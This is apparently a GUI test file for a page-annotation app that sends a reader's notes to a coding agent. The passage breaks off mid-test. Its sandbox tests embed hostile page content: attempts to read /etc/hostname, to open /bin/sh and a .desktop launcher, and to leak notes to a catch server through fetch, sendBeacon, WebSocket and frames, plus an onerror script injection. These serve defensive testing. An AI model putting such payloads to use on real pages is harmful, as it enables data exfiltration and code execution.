"""The real window, worked with a real mouse and keyboard on a display of its own."""
import json, os, re, secrets, shutil, socket, sqlite3, subprocess, sys, threading, time, unittest, urllib.request
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent))
import still  # nothing here reaches the desktop
from rig import ROOT, Rig

PAGES = ROOT / "tests/pages"
CLAUDE = {"CLAUDECODE": "1"}
PLAIN = "<!doctype html><title>Seeds</title><style>body{margin:60px;font:20px sans-serif}</style><h1 id='top'>Seeds</h1><p>Beans go in first.</p><p>Then the peas.</p>"


def island(path, name="report-notes"):
    m = re.search(r'id="%s"[^>]*>(.*?)</script' % name, path.read_text(), re.S)
    return json.loads(m[1]) if m and m[1].strip() else {}


def words(path):
    return [n["text"] for v in island(path).values() for n in v]


def label(path):
    m = re.search(r'<script[^>]*id="report-notes"[^>]*\sdata-label="([^"]*)"', path.read_text())
    return m[1] if m else None


class Window(unittest.TestCase):
    def setUp(self):
        self.r = Rig(); self.addCleanup(self.r.stop)

    def up(self, page):
        self.r.until(lambda: self.r.js("document.readyState", page.name) == "complete", 20, page.name)
        time.sleep(0.7)

    def note(self, page, where, text):
        x, y = self.r.where(where, page.name)
        self.r.click(x, y)
        # the button stands in the margin beside the passage
        left = self.r.js(f"document.querySelector({json.dumps(where)}).getBoundingClientRect().x", page.name)
        top = self.r.js(f"document.querySelector({json.dumps(where)}).getBoundingClientRect().y", page.name)
        self.r.click(left - 18, top + self.r.top(page.name) + 10)
        self.r.type(text); self.r.key("ctrl+Return")

    def test_a_page_done_long_ago_opens_with_the_bar_over_it(self):
        # The window is sent the sixty pages done last. One done before those opened with no name, no "done" and no "send".
        page = self.r.page("seeds.html", PLAIN); self.r.cli("add", page); self.r.cli("done", page)
        many = [self.r.page(f"n{n}.html", PLAIN.replace("Seeds", f"N{n}")) for n in range(61)]
        code = "import sys; sys.path.insert(0, sys.argv[1]); from hotiron.store import Store; s = Store(); [s.set_status(s.add(p)['id'], 'done') for p in sys.argv[2:]]"
        subprocess.run([sys.executable, "-c", code, ROOT / "lib", *many], env=self.r.env, check=True)
        self.r.start("open", many[-1]); self.up(many[-1]); listed = self.r.top(many[-1].name)
        self.r.cli("open", page); self.up(page); self.r.until(lambda: self.r.top(page.name) == listed, 5, "the bar over the old page")
        self.r.key("ctrl+d"); self.r.until(lambda: re.search(r"^new .*\n.*seeds\.html", self.r.cli("list"), re.M), 5, "its own button, putting it back")
        self.assertEqual(self.r.complaints(), [])

    def window(self):
        return subprocess.run(["pgrep", "-f", f"[q]ml .*Main.qml.*{self.r.dir}"], capture_output=True, text=True).stdout.split()

    def test_a_window_goes_when_its_desk_is_killed(self):
        # Killed outright, as the shell's restart does it: a window left behind shows an old list and can't save a note.
        page = self.r.page("seeds.html", PLAIN); self.r.cli("add", page); self.r.start("open", page); self.up(page)
        self.assertEqual(len(self.window()), 1); self.r.app.kill(); self.r.app.wait()
        self.r.until(lambda: not self.window(), 5, "the end of the window")

    def test_a_page_that_never_draws_is_tried_without_the_card_and_then_the_person_is_told(self):
        # The engine can't be made to draw nothing for good here, so the page's count of its own frames is held at none,
        # which is what the window goes by.
        page = self.r.page("seeds.html", PLAIN); self.r.cli("add", page)
        still = ("import sys, pathlib; sys.path.insert(0, sys.argv[1]); real = pathlib.Path.read_text\n"
                 "def read(self, *a, **k):\n    t = real(self, *a, **k); return t.replace('beats++', 'beats') if self.name == 'guest.js' else t\n"
                 "pathlib.Path.read_text = read\nfrom hotiron.cli import main; sys.exit(main(sys.argv[2:]))")
        self.r.app = subprocess.Popen([sys.executable, "-c", still, ROOT / "lib", "open", page], env=self.r.env, stdout=open(self.r.dir / "out", "w"), stderr=subprocess.STDOUT)
        self.r.until(self.window, 20, "the window"); was = self.window(); self.up(page)
        def focus():
            for w in self.r.xdo("search", "--name", "^Hotiron$").split(): self.r.xdo("windowfocus", w)
        focus(); self.r.until(lambda: self.window() and self.window() != was, 30, "the window again, off the card"); self.assertNotIn("notify-send", self.r.actions())
        self.r.until(lambda: focus() or "can't draw this page" in self.r.actions(), 40, "word to the person")
        self.assertIn("draws nothing even opened again", self.r.log()); self.assertEqual(self.r.complaints(), [])

    def test_a_page_the_graphics_card_lost_comes_back_drawn_without_it_with_a_half_typed_note(self):
        # Issue 6. The engine can't be made to lose its context on the rig without filling a real graphics card, which
        # other programs share; so the rig writes what the engine writes then, again and again, into the window's log.
        page = self.r.page("seeds.html", PLAIN); self.r.cli("add", page); self.r.start("open", page); self.up(page)
        self.note(page, "p:nth-of-type(2)", "Kept"); self.r.until(lambda: words(page) == ["Kept"], 5, "the note in the file")
        x, y = self.r.where("p", page.name); self.r.click(x, y)
        left = self.r.js("document.querySelector('p').getBoundingClientRect().x", page.name)
        top = self.r.js("document.querySelector('p').getBoundingClientRect().y", page.name)
        self.r.click(left - 18, top + self.r.top(page.name) + 10); self.r.type("Half typed"); time.sleep(.5)
        drafts = "Object.keys(localStorage).filter(k => k.startsWith('hotiron-draft:')).map(k => localStorage.getItem(k)).join('|')"
        self.assertEqual(self.r.js(drafts, page.name), "Half typed")
        window = lambda: subprocess.run(["pgrep", "-f", f"[q]ml .*Main.qml.*{self.r.dir}"], capture_output=True, text=True).stdout.split()
        was = window(); self.assertEqual(len(was), 1)
        with open(self.r.dir / "state/hotiron/window.log", "a") as log:
            for _ in range(12):
                log.write("[1:2:1218/092000.000:ERROR:shared_context_state.cc(1313)] SharedContextState context lost via Skia OOM.\n"); log.flush(); time.sleep(.03)
        self.r.until(lambda: window() and window() != was, 25, "the window again")
        flags = lambda: b"".join(Path(f"/proc/{w}/environ").read_bytes() for w in window()).partition(b"QTWEBENGINE_CHROMIUM_FLAGS=")[2].partition(b"\0")[0]
        self.r.until(flags, 5, "the new window's surroundings")  # a program just started has none for a moment
        self.assertIn(b"--disable-gpu", flags(), "the page engine off the card")
        self.up(page)
        self.assertEqual(self.r.js(drafts, page.name), "Half typed", "the note being typed is as it was left")
        self.assertEqual(words(page), ["Kept"])
        self.assertIn("lost the page's drawing context", (self.r.dir / "out").read_text())
        self.assertEqual(self.r.complaints(), [])

    def test_sending_hands_your_notes_to_the_agent_that_is_waiting(self):
        page = self.r.page("seeds.html", PLAIN)
        agent = self.r.listen("add", page, "--ask", "Right order?", "--wait", **CLAUDE)
        time.sleep(1); self.r.start("open", page); self.up(page)
        self.note(page, "p", "Peas first")
        self.r.until(lambda: words(page) == ["Peas first"], 5, "the note in the file")
        self.r.key("Return"); time.sleep(1); self.assertIsNone(agent.poll(), "Enter alone is too easy to send with")
        self.r.key("Escape"); self.r.key("Escape"); self.r.key("Return"); time.sleep(1); self.assertIsNone(agent.poll(), "Enter on a card opens it")
        self.r.key("ctrl+shift+Return")
        out, _ = agent.communicate(timeout=10)
        self.assertEqual(agent.returncode, 0, out)
        self.assertIn("Peas first", out); self.assertIn(str(page), out)
        self.assertRegex(out, r"\[p-beans-go-in-first\] Beans go in first\.")
        self.assertIn("sent", self.r.cli("list")); self.assertNotIn("wl-copy", self.r.actions())
        self.assertEqual(self.r.complaints(), [])

    def test_a_brief_saves_itself_and_is_sent(self):
        page = self.r.page("brief.html", copy=PAGES / "brief.html")
        agent = self.r.listen("add", page, "--wait", **CLAUDE)
        time.sleep(1); self.r.start("open", page); self.up(page)
        self.r.click(*self.r.where("#sec-finding .note-btn", page.name))
        self.r.type("What about the east side"); self.r.key("ctrl+Return")
        self.r.until(lambda: words(page) == ["What about the east side"], 8, "the note in the file")
        self.r.key("Escape")
        self.r.until(lambda: not self.r.js("!!document.querySelector('dialog[open]')", page.name), 4, "the dialog shut")
        self.r.key("ctrl+shift+Return")
        out, _ = agent.communicate(timeout=12)
        self.assertIn("[sec-finding]", out); self.assertIn("What about the east side", out)
        self.assertEqual(self.r.complaints(), [])

    def test_an_older_page_with_notes_is_saved_into_its_file(self):
        page = self.r.page("kit.html", copy=PAGES / "kit.html")
        self.r.cli("add", page, **CLAUDE); self.r.start("open", page); self.up(page)
        self.r.click(*self.r.where("#colour .note-btn", page.name))
        self.r.type("Grey please"); self.r.key("ctrl+Return")
        self.r.until(lambda: words(page) == ["Grey please"], 5, "the note in the file")
        self.r.key("Escape"); time.sleep(0.5); self.r.key("ctrl+shift+Return")
        self.r.until(lambda: "wl-copy" in self.r.actions(), 5, "the clipboard")
        self.assertIn("Grey please", (self.r.dir / "clip").read_text())
        self.assertIn("Grey please", self.r.cli("news", **CLAUDE) or subprocess.run([ROOT / "bin/hotiron", "news"], cwd=page.parent, env=self.r.env, capture_output=True, text=True).stdout)

    def test_the_sections_panel_of_an_older_brief_opens_where_there_is_room(self):
        page = self.r.page("brief.html", copy=PAGES / "brief.html"); self.r.cli("add", page); self.r.start("open", page); self.up(page)
        bar = lambda: self.r.js("(()=>{const n=document.querySelector('nav.sections'),r=n.getBoundingClientRect(),g=n.querySelector('.rail-grip').getBoundingClientRect(),l=n.querySelector('.rail-list').getBoundingClientRect();return {top:r.top,bottom:r.bottom,bar:g.top,list:l.top,vh:innerHeight,shut:n.classList.contains('rail-folded')}})()", page.name)
        if not bar()["shut"]: self.r.click(*self.r.where(".rail-fold", page.name))
        self.r.until(lambda: bar()["shut"], 4, "the panel folded")
        x, y = self.r.where(".rail-grip span", page.name)
        self.r.xdo("mousemove", str(int(x)), str(int(y)), "mousedown", "1"); time.sleep(.2)
        far = bar()["vh"] - 130 - bar()["bar"]
        for at in (100, 200, 300, 400): self.r.xdo("mousemove", str(int(x) - at), str(int(y + far * at / 400))); time.sleep(.2)
        self.r.xdo("mouseup", "1"); time.sleep(.3)
        low = bar(); self.assertGreater(low["bar"], low["vh"] * .7)
        self.r.click(*self.r.where(".rail-fold", page.name)); self.r.until(lambda: not bar()["shut"], 4, "the panel open"); time.sleep(.2)
        up = bar(); self.assertLessEqual(up["bottom"], up["vh"]); self.assertLess(up["list"], up["bar"]); self.assertLess(abs(up["bar"] - low["bar"]), 3)
        self.r.click(*self.r.where(".rail-fold", page.name)); self.r.until(lambda: bar()["shut"], 4, "the panel folded again"); time.sleep(.2)
        self.assertLess(abs(bar()["bar"] - low["bar"]), 3)

    def test_what_you_note_comes_forward_and_a_film_gives_the_part_you_mean(self):
        d = self.r.dir / "pages"
        subprocess.run(["ffmpeg", "-v", "error", "-f", "lavfi", "-i", "testsrc=d=8:s=640x360", "-f", "lavfi", "-i", "sine=d=8", "-c:v", "libx264", "-pix_fmt", "yuv420p", "-c:a", "aac", d / "film.mp4"], check=True)
        old = (PAGES / "kit.html").read_text()
        self.assertNotIn("fwd-", old)  # a page from before notes could do this
        page = self.r.page("kit.html", old.replace('<div class="notebar"', "<figure id=film><span class=lbl>The film</span><video controls preload=metadata src=film.mp4 style='width:60%'></video></figure><div class=\"notebar\"", 1))
        self.r.cli("add", page, **CLAUDE); self.r.start("open", page); self.up(page)
        js = lambda code: self.r.js(code, page.name)
        was = js("document.querySelector('#film video').getBoundingClientRect().width")
        self.r.click(*self.r.where("#film .note-btn", page.name))
        self.r.until(lambda: js("!!document.querySelector('.fwd-track canvas[data-drawn]')"), 8, "the sound's shape")
        time.sleep(1)
        self.assertGreater(js("document.querySelector('#film video').getBoundingClientRect().width"), was * 1.1)
        self.assertLessEqual(js("document.querySelector('#film').getBoundingClientRect().bottom"), js("document.querySelector('#d-note').getBoundingClientRect().top"))
        x, y, w = js("(()=>{const r=document.querySelector('.fwd-track').getBoundingClientRect();return [r.x,r.y,r.width]})()")
        y += self.r.top(page.name) + 20
        self.r.xdo("mousemove", str(int(x + w * .25)), str(int(y)), "mousedown", "1"); time.sleep(.2)
        for at in (.35, .5): self.r.xdo("mousemove", str(int(x + w * at)), str(int(y))); time.sleep(.2)
        self.r.xdo("mouseup", "1"); time.sleep(.4)
        self.r.key("alt+p"); time.sleep(1); self.assertGreater(js("document.querySelector('#film video').currentTime"), 2.1)
        self.r.key("alt+s"); time.sleep(.6); self.assertTrue(js("!!document.querySelector('.fwd-ink')"))
        if os.environ.get("SHOTS"): self.r.shot(Path(os.environ["SHOTS"]) / "hotiron-forward.png")
        self.r.type("Too fast"); self.r.key("ctrl+Return")
        self.r.until(lambda: words(page), 6, "the note in the file")
        self.assertRegex(words(page)[0], r"^\[film\.mp4 0:0[12]\.\d\d–0:0[34]\.\d\d; still 0:0[2-4]\.\d\d\] Too fast$")
        self.r.key("Escape")
        self.r.until(lambda: not js("!!document.querySelector('.fwd-stage,dialog[open]')"), 4, "the page back as it was")
        self.r.key("ctrl+shift+Return")
        self.r.until(lambda: "wl-copy" in self.r.actions(), 5, "the notes sent")
        self.assertRegex((self.r.dir / "clip").read_text(), r"film\.mp4 0:0")
        self.assertEqual(self.r.complaints(), [])

    def test_a_film_takes_youtubes_keys_and_esc_brings_it_back_from_the_whole_screen(self):
        d = self.r.dir / "pages"
        subprocess.run(["ffmpeg", "-v", "error", "-f", "lavfi", "-i", "testsrc=d=30:s=640x360:r=25", "-f", "lavfi", "-i", "sine=d=30", "-c:v", "libx264", "-pix_fmt", "yuv420p", "-c:a", "aac", d / "film.mp4"], check=True)
        page = self.r.page("film.html", PLAIN + "<video id=v controls preload=auto src=film.mp4 style='width:60%'></video>")
        self.r.cli("add", page); self.r.start("open", page); self.up(page)
        js = lambda code: self.r.js(code, page.name)
        self.r.until(lambda: js("document.querySelector('#v').readyState >= 1"), 10, "the film's length")
        js("document.querySelector('#v').focus()")
        at = lambda: js("document.querySelector('#v').currentTime")
        self.r.key("shift+period", "shift+period", "shift+comma")
        self.assertEqual(js("document.querySelector('#v').playbackRate"), 1.25)
        self.r.key("l"); self.r.until(lambda: abs(at() - 10) < .1, 3, "ten seconds on")
        self.r.key("Left"); self.r.until(lambda: abs(at() - 5) < .1, 3, "five back")
        self.r.key("6"); self.r.until(lambda: abs(at() - 18) < .1, 3, "six tenths in")
        self.r.key("m"); self.assertTrue(js("document.querySelector('#v').muted"))
        self.r.key("space"); self.r.until(lambda: not js("document.querySelector('#v').paused"), 3, "playing")
        self.r.key("k"); self.r.until(lambda: js("document.querySelector('#v').paused"), 3, "paused")
        self.assertTrue(js("document.hasFocus()"), "the keys stayed with the film, not the cards")
        self.r.key("f"); self.r.until(lambda: js("!!document.fullscreenElement"), 5, "the whole screen")
        was = at(); self.r.key("Right"); self.r.until(lambda: abs(at() - was - 5) < .1, 3, "five on, on the whole screen")
        was = at(); self.r.key("bracketright"); self.r.until(lambda: abs(at() - was - 1 / 30) < .01, 3, "a frame on")
        self.r.key("Escape"); self.r.until(lambda: not js("!!document.fullscreenElement"), 5, "back in the page")
        time.sleep(.5); self.assertTrue(js("document.hasFocus()"), "Esc out of the whole screen stays on the page")
        self.assertEqual(self.r.complaints(), [])

    def test_a_film_clicked_plays_aloud_though_the_page_muted_it(self):
        d = self.r.dir / "pages"
        subprocess.run(["ffmpeg", "-v", "error", "-f", "lavfi", "-i", "testsrc=d=30:s=640x360:r=25", "-f", "lavfi", "-i", "sine=d=30", "-c:v", "libx264", "-pix_fmt", "yuv420p", "-c:a", "aac", d / "film.mp4"], check=True)
        page = self.r.page("films.html", PLAIN + "<video id=a muted loop preload=auto src=film.mp4 style='width:60%'></video>"
                           "<video id=b controls muted autoplay loop preload=auto src=film.mp4 style='width:60%;display:block;margin-top:40px'></video>")
        self.r.cli("add", page); self.r.start("open", page); self.up(page)
        js = lambda code: self.r.js(code, page.name)
        state = lambda v: js(f"(v=>[v.paused,v.muted])(document.querySelector('#{v}'))")
        self.r.until(lambda: js("document.querySelector('#a').readyState >= 2 && !document.querySelector('#b').paused"), 10, "both films ready, the second playing muted")
        self.r.click(*self.r.where("#a", page.name))
        self.r.until(lambda: state("a") == [False, False], 3, "the film with no controls playing aloud")
        self.r.click(*self.r.where("#b", page.name))
        self.r.until(lambda: state("b") == [False, False], 3, "the muted film that was playing now playing aloud")
        time.sleep(.5); self.r.click(*self.r.where("#b", page.name))
        self.r.until(lambda: state("b") == [True, False], 3, "clicked again while it plays aloud, it pauses")
        self.assertEqual(self.r.complaints(), [])

    def test_a_page_slow_to_draw_still_shows_the_note_box_and_lets_the_passage_go(self):
        # A heavy page can hold the animation clock still for minutes. Here it is held all but still on purpose.
        page = self.r.page("kit.html", (PAGES / "kit.html").read_text())
        self.r.cli("add", page, **CLAUDE); self.r.start("open", page); self.up(page)
        js = lambda code: self.r.js(code, page.name)
        crawl = "document.querySelectorAll('[data-fwd-el],#d-note').forEach(e=>e.getAnimations().forEach(a=>{if(!a.animationName&&!a.transitionProperty)a.playbackRate=1e-4}))"
        for _ in range(2):
            self.r.click(*self.r.where(".notable > .note-btn", page.name)); js(crawl)
            self.r.until(lambda: js("(d=>d.open&&getComputedStyle(d).clipPath==='none'&&!!d.closest('.fwd-stage'))(document.getElementById('d-note'))"), 3, "the note box beside its passage")
            self.r.key("Escape"); js(crawl)
            self.r.until(lambda: not js("!!document.querySelector('.fwd-stage,.fwd-shade,[data-fwd-el],dialog[open]')"), 3, "the page back at rest")
        self.assertEqual(self.r.complaints(), [])

    def test_the_note_box_shows_again_after_the_engine_cleared_its_memory_while_one_was_closing(self):
        # 2026-12-22: "notes disappear and cannot be seen sometimes". The finished closing animation was cleared from memory
        # before the page let go of it, and every note box after that opened clipped to nothing. Pages made before
        # forward.js held on to it carry their own copy, so the first page here lets go the way they do.
        mine = (ROOT / "web/forward.js").read_text(); old = mine.replace("s.going[2].finished", "var last = s.going[2]; s.going = null; last.finished")
        self.assertNotEqual(old, mine)
        kit = (PAGES / "kit.html").read_text()
        for name, text in (("carries.html", kit.replace("</body>", "<script>" + old + "</script></body>")), ("given.html", kit)):
            with self.subTest(name):
                page = self.r.page(name, text); js = lambda code: self.r.js(code, name)
                self.r.cli("add", page, **CLAUDE); self.r.start("open", page) if name == "carries.html" else self.r.cli("open", page); self.up(page)
                for _ in range(3):
                    self.r.click(*self.r.where(".notable > .note-btn", name))
                    self.r.until(lambda: js("(d=>d.open&&getComputedStyle(d).clipPath==='none'&&!!d.closest('.fwd-stage'))(document.getElementById('d-note'))"), 3, "the note box, to be seen")
                    # The passage takes longer home than its box, so there is time to clear memory between the two.
                    self.r.key("Escape"); js("document.querySelectorAll('[data-fwd-el]').forEach(e=>e.getAnimations().forEach(a=>{a.playbackRate=.1}))"); time.sleep(.1)
                    self.r.ask("HeapProfiler.collectGarbage", {}, name)
                    self.r.until(lambda: not js("!!document.querySelector('.fwd-stage')"), 3, "the page back at rest")
        self.assertEqual(self.r.complaints(), [])

    def test_markdown_is_drawn_and_its_file_is_never_written(self):
        text = "---\na: 1\n---\n# Beds\n\nDig the *long* bed.\n\n<script>document.title='no'</script>\n<img src=x onerror=\"document.title='no'\">\n\n- [ ] dig\n"
        page = self.r.page("beds.md", text)
        self.r.cli("add", page, **CLAUDE); self.r.start("open", page)
        self.r.until(lambda: self.r.js("document.querySelector('main h1')?.textContent", "beds.md") == "Beds", 15, "the page"); time.sleep(0.7)
        self.assertEqual(self.r.js("document.title", "beds.md"), "Beds")
        x, y = self.r.where("main p", "beds.md"); self.r.click(x, y)
        left, top = self.r.js("(()=>{const r=document.querySelector('main p').getBoundingClientRect();return [r.x,r.y]})()", "beds.md")
        self.r.click(left - 18, top + self.r.top("beds.md") + 10); self.r.type("Both beds"); self.r.key("ctrl+Return"); time.sleep(0.6); self.r.key("ctrl+shift+Return")
        self.r.until(lambda: "wl-copy" in self.r.actions(), 6, "the clipboard")
        self.assertIn("[L6] Dig the long bed.", (self.r.dir / "clip").read_text())
        self.assertEqual(page.read_text(), text)

    def test_nothing_new_sends_nothing(self):
        page = self.r.page("seeds.html", PLAIN)
        agent = self.r.listen("add", page, "--wait", **CLAUDE); self.addCleanup(agent.wait); self.addCleanup(agent.kill)
        time.sleep(1); self.r.start("open", page); self.up(page)
        self.r.key("ctrl+shift+Return"); time.sleep(1.5)
        self.assertIsNone(agent.poll()); self.assertIn("new ", self.r.cli("list"))

    def test_a_page_cannot_send_or_reach_the_window(self):
        trap = PLAIN + """<a id=run href=run.desktop>x</a><script>
          for (const t of [document, window, document.body]) t.dispatchEvent(new KeyboardEvent('keydown', {key:'Enter', bubbles:true, ctrlKey:true, shiftKey:true}));
          console.debug(JSON.stringify({what:'send'})); console.debug('{"what":"link","url":"file:///bin/sh"}');
          window.seen = [typeof hotiron, typeof qt];
          fetch('file:///etc/hostname').then(r => r.text()).then(t => window.read = t, () => window.read = 'refused');</script>"""
        page = self.r.page("trap.html", trap); (page.parent / "run.desktop").write_text("[Desktop Entry]\nExec=xdg-open bad\n")
        agent = self.r.listen("add", page, "--wait", **CLAUDE); self.addCleanup(agent.wait); self.addCleanup(agent.kill)
        time.sleep(1); self.r.start("open", page); self.up(page)
        self.note(page, "p", "hello"); self.r.until(lambda: words(page), 5, "the note")
        time.sleep(1.2)
        self.assertIsNone(agent.poll(), "a page sent the notes by itself")
        self.assertEqual(self.r.js("window.seen", page.name), ["undefined", "undefined"]); self.assertEqual(self.r.js("window.read", page.name), "refused")
        self.r.click(*self.r.where("#run", page.name)); time.sleep(0.8)
        self.assertEqual(self.r.actions().strip(), "")

    def test_enter_belongs_to_whatever_holds_the_focus(self):
        page = self.r.page("own.html", PLAIN + """<button class=option id=b onclick="window.hit=(window.hit||0)+1">Choose</button><sealed-box id=s style="display:block"></sealed-box><script>
          customElements.define('sealed-box', class extends HTMLElement { connectedCallback() { const r = this.attachShadow({mode:'closed'}); r.innerHTML = '<textarea style="width:100%;height:80px"></textarea>'; window.box = r.firstChild; } })</script>""")
        agent = self.r.listen("add", page, "--wait", **CLAUDE); self.addCleanup(agent.wait); self.addCleanup(agent.kill)
        time.sleep(1); self.r.start("open", page); self.up(page)
        self.note(page, "p", "hello"); self.r.until(lambda: words(page), 5, "the note")
        self.r.click(*self.r.where("#b", page.name)); self.r.key("Return"); time.sleep(0.5)
        self.assertEqual(self.r.js("window.hit", page.name), 2)
        self.r.click(*self.r.where("#s", page.name)); self.r.type("a"); self.r.key("Return"); self.r.type("b"); time.sleep(0.8)
        self.assertEqual(self.r.js("window.box.value", page.name), "a\nb")
        self.assertIsNone(agent.poll(), "Enter in a control sent the notes")

    def test_a_page_reaches_nothing_but_its_own_addresses(self):
        # The page holds the reader's notes, so nothing it asks for may go anywhere else: not before a person sends, and
        # not then either (only the window sends). Every way a page could reach out, aimed at a server it does not own.
        from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
        hits = []
        class Catch(BaseHTTPRequestHandler):
            def do_GET(self): hits.append(self.path); self.send_response(200); self.send_header("Content-Length", "0"); self.end_headers()
            do_POST = do_GET
            def log_message(self, *a): pass
        far = ThreadingHTTPServer(("127.0.0.1", 0), Catch); threading.Thread(target=far.serve_forever, daemon=True).start(); self.addCleanup(far.server_close); self.addCleanup(far.shutdown)
        out = f"http://127.0.0.1:{far.server_port}"
        d = self.r.dir / "pages"; subprocess.run(["magick", "-size", "40x30", "xc:#804020", d / "own.png"], check=True)
        (d / "w.js").write_text(f"fetch('{out}/from-a-worker').catch(() => 0)")
        subprocess.run(["magick", "-size", "60x80", "xc:white", d / "own.pdf"], check=True); (d / "beside.html").write_text("<p>Beside")
        page = self.r.page("far.html", PLAIN + f"""<script>window.stopped = []; addEventListener('securitypolicyviolation', e => stopped.push(e.blockedURI))</script>
          <img id=own src=own.png><iframe src=own.pdf></iframe><iframe src=beside.html></iframe><img src="{out}/picture"><iframe src="{out}/frame"></iframe>
          <iframe src="data:text/html,<script>parent.postMessage('ran', '*'); fetch('{out}/from-a-data-frame')</script>"></iframe><video src="{out}/film"></video>
          <script>addEventListener('message', e => window.ran = e.data); fetch('{out}/fetch').then(() => window.went = 'yes', () => window.went = 'no'); new Worker('w.js');
          try {{ navigator.sendBeacon('{out}/beacon', 'notes') }} catch (e) {{}} try {{ new WebSocket('{out.replace("http", "ws")}/socket') }} catch (e) {{}}
          const css = document.createElement('link'); css.rel = 'stylesheet'; css.href = '{out}/style'; document.head.append(css);
          const f = document.createElement('iframe'); document.body.append(f); try {{ f.contentWindow.fetch('{out}/from-a-blank-frame').catch(() => 0) }} catch (e) {{}}</script>""")
        self.r.start("open", page); self.up(page)
        self.r.until(lambda: self.r.js("window.went", page.name), 6, "the page's own fetch to settle"); time.sleep(1.5)
        self.assertEqual(hits, [], "a page reached a server that isn't its own")
        self.assertEqual(self.r.js("window.went", page.name), "no")
        self.assertEqual(self.r.js("window.ran", page.name), "ran", "a frame made of data runs, held by the page's walls (a PDF's frame is one)")
        self.assertGreater(self.r.js("document.querySelector('#own').naturalWidth", page.name), 0, "what is its own still shows")
        self.assertEqual([u for u in self.r.js("window.stopped", page.name) if not re.match(r"(https?|wss?)://127\.0\.0\.1:%d" % far.server_port, u)], [], "its own PDF and pages stopped")

    def test_a_page_in_a_folder_whose_name_an_address_must_spell_out_opens_and_opens_again(self):
        # The window took such a page's own first load for a page wandering off, and showed nothing without a word.
        page = self.r.page("Seed sheets/50% caf\u00e9 #2/seeds.html", PLAIN); self.r.cli("add", page); self.r.start("open", page)
        shown = lambda: self.r.js("document.querySelector('h1')?.textContent || ''", page.name)
        self.r.until(lambda: shown() == "Seeds", 12, "the page drawn")
        self.r.js("window.old = 1", page.name); page.write_text(PLAIN.replace(">Seeds</h1>", ">Bulbs</h1>")); self.r.key("ctrl+r")
        self.r.until(lambda: shown() == "Bulbs", 8, "the page as it is now")
        self.assertEqual(self.r.complaints(), [])

    def test_a_page_shows_the_app_its_agent_named_and_nothing_else(self):
        from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
        hits = []
        def server(name, body=b""):
            class App(BaseHTTPRequestHandler):
                def do_GET(self):
                    hits.append((name, self.path)); self.send_response(200); self.send_header("Content-Type", "text/html"); self.send_header("Content-Length", str(len(body))); self.end_headers(); self.wfile.write(body)
                def do_POST(self):
                    self.rfile.read(int(self.headers["Content-Length"])); self.do_GET()
                def log_message(self, *a): pass
            s = ThreadingHTTPServer(("127.0.0.1", 0), App); threading.Thread(target=s.serve_forever, daemon=True).start(); self.addCleanup(s.server_close); self.addCleanup(s.shutdown)
            return f"http://127.0.0.1:{s.server_port}"
        other = server("other")
        app = server("app", f"""<h1>The app</h1><script>const say = m => parent.postMessage(m, '*'); say('runs');
          fetch('/data', {{ method: 'POST', body: 'x' }}).then(r => r.text()).then(() => say('asks its own server'));
          fetch('{other}/from-the-app').then(() => say('GOT OUT'), () => 0); location.hash === '#wander' && (location = '{other}/wandered')</script>""".encode())
        page = self.r.page("live.html", PLAIN + f"""<script>window.heard = []; addEventListener('message', e => heard.push(e.data)); fetch('{app}/from-the-page').then(() => heard.push('PAGE READ IT'), () => heard.push('page held'))</script>
          <iframe id=app src="about:blank"></iframe><iframe src="{other}/frame"></iframe><img src="{app}/picture"><script>document.querySelector('#app').src = '{app}/index.html?a=1#day'</script><iframe src="{app}/two#wander"></iframe>""")
        r = subprocess.run([ROOT / "bin/hotiron", "add", page], env=self.r.env, capture_output=True, text=True)
        self.assertEqual(r.returncode, 2); self.assertIn("--app", r.stderr)
        self.r.cli("add", page, "--app", app); self.r.start("open", page); self.up(page); time.sleep(2)
        self.assertEqual([h for h in hits if h[0] == "app"], [], "nothing reaches the app before a yes: a page can put unsent notes in the address it gives it")
        if os.environ.get("SHOTS"): self.r.shot(Path(os.environ["SHOTS"]) / "app-card.png")
        self.r.key("Right", "Return"); self.up(page)
        heard = lambda: self.r.js("window.heard", page.name) or []
        self.r.until(lambda: {"runs", "asks its own server", "page held"} <= set(heard()), 10, "the app running in the page"); time.sleep(1.5)
        self.assertFalse({"GOT OUT", "PAGE READ IT"} & set(heard()))
        self.assertEqual([h for h in hits if h[0] == "other"], [], "an app nobody named was reached")
        self.assertIn(("app", "/index.html?a=1"), hits); self.assertFalse({("app", "/from-the-page"), ("app", "/picture")} & set(hits), "a page reaches its app only by showing it")

    def test_webrtc_and_a_warmed_up_connection_reach_nothing_past_this_machine(self):
        # A page's walls don't govern these two, so the window sends the engine to a proxy that isn't there (desk.shut).
        # Servers stand at this machine's own address on its network and at another port on loopback, which Chromium would let skip a proxy.
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            try:
                s.connect(("192.0.2.1", 9)); here = s.getsockname()[0]  # no packet is sent
            except OSError:
                self.skipTest("no network address but loopback")
        u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); u.bind((here, 0)); u.settimeout(0.2); self.addCleanup(u.close)
        t = socket.socket(); t.bind((here, 0)); t.listen(8); t.settimeout(0.2); self.addCleanup(t.close)
        w = socket.socket(); w.bind((here, 0)); w.listen(8); w.settimeout(0.2); self.addCleanup(w.close)
        t2 = socket.socket(); t2.bind(("127.0.0.1", 0)); t2.listen(8); t2.settimeout(0.2); self.addCleanup(t2.close)
        w2 = socket.socket(); w2.bind(("127.0.0.1", 0)); w2.listen(8); w2.settimeout(0.2); self.addCleanup(w2.close)
        # A server's name is looked up before any connection, and the name itself can carry the notes.
        mark = "notes" + secrets.token_hex(6)
        subprocess.run(["gcc", "-shared", "-fPIC", "-o", self.r.dir / "lookups.so", ROOT / "tests/lookups.c", "-ldl"], check=True); self.r.env["LD_PRELOAD"] = str(self.r.dir / "lookups.so")
        hits, done = [], threading.Event()
        def watch():
            while not done.is_set():
                for sock, name in ((u, "udp"), (t, "turn over tcp"), (w, "warmed up"), (t2, "turn on loopback"), (w2, "warmed up on loopback")):
                    try:
                        sock.recvfrom(2048) if name == "udp" else sock.accept()[0].close(); hits.append(name)
                    except OSError:
                        pass
        threading.Thread(target=watch, daemon=True).start(); self.addCleanup(done.set)
